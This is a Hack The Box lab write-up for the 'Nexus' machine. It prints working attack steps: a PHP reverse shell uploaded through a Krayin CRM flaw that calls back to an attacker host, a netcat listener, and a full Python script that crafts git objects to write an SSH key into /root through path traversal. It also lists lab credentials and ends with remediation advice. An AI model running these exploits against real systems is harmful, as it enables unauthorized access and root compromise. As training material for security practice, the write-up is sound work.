# Nexus — HTB (Easy / Linux)

> **Difficulty:** Easy
> **OS:** Linux
> **Author(s):** TheCyberGeek & k1ph4ru

## Synopsis

Nexus is an easy-difficulty Linux machine built around a chain of credential leaks and a Python path-traversal bug.

An exposed **Gitea** instance leaks a `.env` file (and an older commit) containing a database password, while a **job posting** on the main site discloses valid email addresses / usernames. Those leaked credentials grant access to a **Krayin CRM** instance (v2.2.0) which is vulnerable to **CVE-2026-38526** — an unrestricted PHP file upload via the TinyMCE endpoint, leading to RCE as `www-data`.

Enumerating the Krayin configuration reveals a reused database password that works for **SSH** as the user `jones`. Finally, a **Gitea template-sync** systemd service running as `git`/`root` uses an unsanitized `os.path.join()` on paths taken from `git ls-tree`, allowing **directory traversal**. By crafting raw git objects containing `..` path components, we write an SSH key into `/root/.ssh/authorized_keys` and get a shell as **root**.

### Skills Required
- Basic web enumeration (vhost/subdomain fuzzing)
- Linux fundamentals
- Python scripting
- Basic Git usage

### Skills Learned
- Gitea enumeration (repos + commit history)
- Krayin CRM exploitation (CVE-2026-38526)
- Exploiting an unsanitized `os.path.join()` in Python (directory traversal)
- Crafting raw git objects to bypass `verify_path()`

---

## Enumeration

### Nmap

Start with a full TCP port scan, then run service/script detection against the open ports only.

```bash
# Fast full-port sweep, collect open ports into a variable
ports=$(nmap -p- --min-rate=1000 -T4 10.129.234.54 | grep '^[0-9]' | cut -d '/' -f 1 | tr '\n' ',' | sed s/,$//)

# Targeted service + default-script scan
nmap -p$ports -sC -sV 10.129.234.54
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://nexus.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
```

Only two ports are exposed:
- **22/tcp** — OpenSSH 9.6p1 (Ubuntu)
- **80/tcp** — nginx 1.24.0, redirecting to `http://nexus.htb/`

Because the web server redirects to a hostname, add it to `/etc/hosts` so name resolution works locally.

```bash
echo "10.129.234.54 nexus.htb" | sudo tee -a /etc/hosts
```

![[Pasted image 20261017161513.png]]

### Web — nexus.htb

Visiting the site presents a government-backed energy company page. Browsing to the **careers** section reveals a job posting for *"Operations Specialist – Customer Platforms."*

The posting lists two email addresses for document submission, which immediately give us candidate usernames for later:

- `careers@nexus.htb`
- `j.matthew@nexus.htb`

> These mails are worth noting — they come in handy for the Krayin login.

![[Pasted image 20261017163053.png]]

There is no other obvious functionality on the landing page, so we move on to subdomain / vhost discovery.

---

## Foothold

### Subdomain / vhost fuzzing

Fuzz the `Host` header to find virtual hosts served by the same nginx instance.

```bash
ffuf -u http://nexus.htb/ \
     -H "Host: FUZZ.nexus.htb" \
     -w /usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt \
     -mc 200
```

Many entries return an identical response size, so filter them out by word count (`-fw`) to surface the real hits:

```bash
ffuf -u http://nexus.htb/ \
     -H "Host: FUZZ.nexus.htb" \
     -w /usr/share/seclists/Discovery/DNS/bitquark-subdomains-top100000.txt \
     -fw 4
```

```
git     [Status: 200, Size: 14879, Words: 1254, Lines: 247]
billing [Status: 302, Size: 390,   Words: 60,   Lines: 12]
```

Two valid subdomains — add both to `/etc/hosts`:

```bash
echo "10.129.234.54 nexus.htb git.nexus.htb billing.nexus.htb" | sudo tee -a /etc/hosts
```

![[Pasted image 20261017162631.png]]

### Gitea enumeration — git.nexus.htb

Browsing `git.nexus.htb` reveals a **Gitea** instance with publicly readable repositories.

![[Pasted image 20261017162656.png]]

Enumerating the repositories, we find a **`krayin-docker-setup`** repo that exposes a `.env` file.

![[Pasted image 20261017162815.png]]

The `.env` references the `billing.nexus.htb` domain, and crucially the Git **commit history** contains an earlier commit that leaks a **database password**. Always check commit history, not just the current file state — secrets are frequently "removed" in a later commit but remain in history.

Two key findings:
- **DB password:** `y27xb3ha!!74GbR`
- **Subdomain:** `billing.nexus.htb`

![[Pasted image 20261017162848.png]]

### Krayin CRM login — billing.nexus.htb

`billing.nexus.htb` hosts a **Krayin CRM** login page. We try the hiring-manager email found in the job posting combined with the DB password from Gitea — the password has been **reused**, so we log straight into the dashboard.

- **Email:** `j.matthew@nexus.htb`
- **Password:** `y27xb3ha!!74GbR` (reused DB password)

![[Pasted image 20261017163037.png]]

The dashboard shows the version running is **Krayin v2.2.0**.

![[Pasted image 20261017163358.png]]

### CVE-2026-38526 — Krayin unrestricted PHP upload → RCE

A search for vulnerabilities in Krayin 2.2.0 leads to **CVE-2026-38526**.

> **Vulnerability:** Unrestricted PHP file upload via `/admin/tinymce/upload` leading to Remote Code Execution.
>
> Reference PoC: `https://github.com/TREXNEGRO/Security-Advisories/blob/main/CVE-2026-38526/poc.md`

Following the PoC:

**1. Capture the session tokens** (needed to authenticate the upload request). From the authenticated browser session, grab the cookies:

```
krayin_crm_session = eyJpdiI6InQzME5mTnRmbjZaWjhnbkVIQ0t0elE9PSIs...
XSRF-TOKEN         = eyJpdiI6IlhIU3VBVVNvY29LSVBEdVV1WENDQmc9PSIs...
```

**2. Prepare a PHP reverse shell.** We use pentestmonkey's shell and set the IP/port to our attacking host:

```bash
wget https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php
```

```php
// php-reverse-shell.php (edit these two lines)
$ip   = '10.10.14.101'; // attacker IP
$port = 4455;           // attacker port
```

**3. Upload via the email composer / TinyMCE "add file" option, intercepting with Burp.**
Compose a new email, attach the file, and intercept the upload. In Burp, forward the request after renaming the uploaded file from `.png` to `.php` (the server fails to restrict the extension server-side).

![[Pasted image 20261017170551.png]]

**4. Start a listener and trigger the shell.**

```bash
sudo nc -lvnp 4455
```

Then request the uploaded file to execute it:

```bash
curl http://billing.nexus.htb/storage/tinymce/<hash>.php
```

The listener catches the connection as `www-data`:

```
connect to [10.10.14.101] from (UNKNOWN) [10.129.234.54]
Linux nexus 6.8.0-106-generic #106-Ubuntu SMP x86_64 GNU/Linux
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![[Pasted image 20261017214847.png]]

### Shell stabilization

Upgrade the dumb shell to a fully interactive PTY:

```bash
# On the target
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z to background

# On the attacker
stty raw -echo; fg

# Back on the target
export TERM=xterm
```

Alternatively `script /dev/null -c /bin/bash` works too.

![[Pasted image 20261017214832.png]]

### Lateral movement — www-data → jones (SSH)

Enumerate the Krayin configuration. The application `.env` on disk contains cleartext DB credentials:

```bash
www-data@nexus:~/krayin$ cat .env
...
DB_USERNAME=krayin
DB_PASSWORD=y27xb3ha!!74GbR
...
```

Check which real users exist on the box:

```bash
www-data@nexus:~/krayin$ cat /etc/passwd | grep bash
...
jones:x:1000:1000:,,,:/home/jones:/bin/bash
git:x:111:112:Git Version Control,,,:/home/git:/bin/bash
```

The user `jones` exists. Given the pattern of password reuse already seen (DB password = Krayin password), try the same password over SSH:

```bash
ssh jones@10.129.234.54
# password: y27xb3ha!!74GbR
```

```
jones@nexus:~$ id
uid=1000(jones) gid=1000(jones) groups=1000(jones),100(users)
```

The reuse holds — we now have an SSH session as `jones`.

```bash
jones@nexus:~$ cat user.txt
```

![[Pasted image 20261017215200.png]]
![[Pasted image 20261017215305.png]]
![[Pasted image 20261017215403.png]]

---

## Privilege Escalation

### Discovery — the template-sync timer

Enumerating further, we find a systemd **timer** firing a template-sync service on a short interval (every ~2 minutes):

```bash
jones@nexus:~$ systemctl list-timers
NEXT                         LEFT    UNIT                       ACTIVATES
Thu 2026-03-05 18:02:00 UTC  1min    gitea-template-sync.timer  gitea-template-sync.service
```

![[Pasted image 20261017220011.png]]

### Root cause — unsanitized `os.path.join()`

Reading the sync script reveals the vulnerability:

```bash
jones@nexus:~$ cat /etc/gitea/template-sync.py
```

The script clones every Gitea repository marked as a **template** and syncs each file's contents into:

```
/home/git/template-staging/<owner>/<repo>/
```

The critical flaw is in how it builds the destination path from the output of `git ls-tree`:

```python
target = os.path.join(stage_path, filepath)   # filepath comes from `git ls-tree`, unsanitized
os.makedirs(os.path.dirname(target), exist_ok=True)
```

`git ls-tree` can emit file paths containing `..`, and `os.path.join()` happily resolves them. There is **no path sanitization**, so a crafted path lets us write files anywhere the `git`/service user can write — classic **directory traversal**.

The staging base is `/home/git/template-staging/<owner>/<repo>/`. To escape all the way to `/root/`, we need **5 levels of `..`**, after which we target `.ssh/authorized_keys` and drop in our own public key.

![[Pasted image 20261017221501.png]]

### Exploitation — crafting raw git objects

Git normally refuses to track paths containing `..` because of its internal `verify_path()` check. We bypass that entirely by writing **raw git objects** (blobs, trees, commit) directly into `.git/objects/`, constructing a tree whose entries encode the `..` traversal.

**1. Generate an SSH keypair for our root access:**

```bash
ssh-keygen -t ed25519 -f /tmp/.k -N ''
```

**2. Log into Gitea as `jones`** (same reused password) and **create a new repository** named `rce`. Mark it as a **template** so the sync service will pick it up.

![[Pasted image 20261017222151.png]]

**3. Clone the repo and build the malicious objects:**

```bash
cd /tmp
git clone http://jones:'y27xb3ha!!74GbR'@git.nexus.htb/jones/rce.git
cd rce
touch README.md
```

Use the following `build.py` to assemble the traversal payload. It writes a blob containing our public key, then nests trees so the resolved path becomes `../../../../../root/.ssh/authorized_keys`:

```python
#!/usr/bin/env python3
import hashlib, zlib, os, subprocess, sys, time

def write_obj(data, t):
    h = ("%s %d" % (t, len(data))).encode() + b"\x00"
    s = h + data
    sha = hashlib.sha1(s).hexdigest()
    d = os.path.join(".git", "objects", sha[:2])
    os.makedirs(d, exist_ok=True)
    p = os.path.join(d, sha[2:])
    if not os.path.exists(p):
        open(p, "wb").write(zlib.compress(s))
    return sha

def entry(mode, name, sha):
    return ("%s %s" % (mode, name)).encode() + b"\x00" + bytes.fromhex(sha)

if not os.path.isdir(".git"):
    print("Run inside git repo"); sys.exit(1)

r = subprocess.run(["cat", "/tmp/.k.pub"], capture_output=True, text=True)
if r.returncode != 0:
    print("ssh-keygen -t ed25519 -f /tmp/.k -N ''"); sys.exit(1)

key    = r.stdout.strip() + "\n"
blob   = write_obj(key.encode(), "blob")
readme = write_obj(b"# Template\n", "blob")

# authorized_keys -> .ssh/ -> root/
ssh_t  = write_obj(entry("100644", "authorized_keys", blob), "tree")
cur    = write_obj(entry("40000", ".ssh", ssh_t), "tree")
fir    = write_obj(entry("40000", "root", cur), "tree")

# stack 4 '..' trees ...
for i in range(4):
    fir = write_obj(entry("40000", "..", fir), "tree")

# ... and a 5th '..' in the root tree alongside a benign README.md
root = write_obj(entry("100644", "README.md", readme) + entry("40000", "..", fir), "tree")

ts  = int(time.time())
c   = "tree %s\nauthor x <x@x> %d +0000\ncommitter x <x@x> %d +0000\n\ninit\n" % (root, ts, ts)
sha = write_obj(c.encode(), "commit")

os.makedirs(os.path.join(".git", "refs", "heads"), exist_ok=True)
open(os.path.join(".git", "refs", "heads", "main"), "w").write(sha + "\n")
print("Done: " + sha)
```

**How the path resolves:** the `for` loop builds 4 nested `..` trees, and the root tree adds a 5th `..` entry. Combined with the `root/.ssh/authorized_keys` tail, the file path emitted by `git ls-tree` is `../../../../../root/.ssh/authorized_keys`, which escapes `/home/git/template-staging/jones/rce/` and lands in `/root/.ssh/`.

**4. Run the builder and force-push:**

```bash
python3 /tmp/build.py
# Done: 025b473292e1fdcdb027771defd8d3d0279c709f

git push -u origin main --force
```

![[Pasted image 20261017222751.png]]

**5. Wait for the timer to fire** (up to ~1–2 minutes) and watch the sync log confirm the traversal write:

```bash
jones@nexus:~$ cat /var/log/template-sync.log
[2026-03-05 18:04:00] Template sync starting
[2026-03-05 18:04:00] Found 2 template repo(s)
[2026-03-05 18:04:00] Syncing template: jones/rce
[2026-03-05 18:04:00]     synced: README.md
[2026-03-05 18:04:00]     synced: ../../../../../root/.ssh/authorized_keys
[2026-03-05 18:04:00] Template sync complete
```

### Root

The sync service wrote our public key to `/root/.ssh/authorized_keys`. Log in as root with the matching private key:

```bash
ssh -i /tmp/.k root@nexus.htb
```

```
root@nexus:~# id
uid=0(root) gid=0(root) groups=0(root)
root@nexus:~# cat /root/root.txt
```

Root flag captured.

---

## Remediation Notes

- **Secrets in Git:** Never commit `.env` files or credentials; secrets removed in a later commit still live in history. Rotate the leaked DB password and purge it from history (`git filter-repo` / BFG).
- **Password reuse:** The same password was reused across the DB, Krayin, SSH, and Gitea. Enforce unique credentials and MFA.
- **Krayin CVE-2026-38526:** Upgrade Krayin past 2.2.0 and restrict upload MIME/extension handling server-side on `/admin/tinymce/upload`.
- **Path traversal in template-sync:** Sanitize/normalize every path derived from `git ls-tree` before `os.path.join()`. Reject any path component equal to `..`, resolve with `os.path.realpath()`, and verify the result stays within `stage_path`. Run the sync service as an unprivileged, sandboxed user without write access to `/root`.

## Credentials & Hosts Summary

| Item | Value |
|------|-------|
| vhosts | `nexus.htb`, `git.nexus.htb`, `billing.nexus.htb` |
| Krayin login | `j.matthew@nexus.htb` : `y27xb3ha!!74GbR` |
| DB creds | `krayin` : `y27xb3ha!!74GbR` |
| SSH (user) | `jones` : `y27xb3ha!!74GbR` |
| SSH (root) | key auth via `/root/.ssh/authorized_keys` (traversal) |
| CVE | CVE-2026-38526 (Krayin unrestricted PHP upload RCE) |
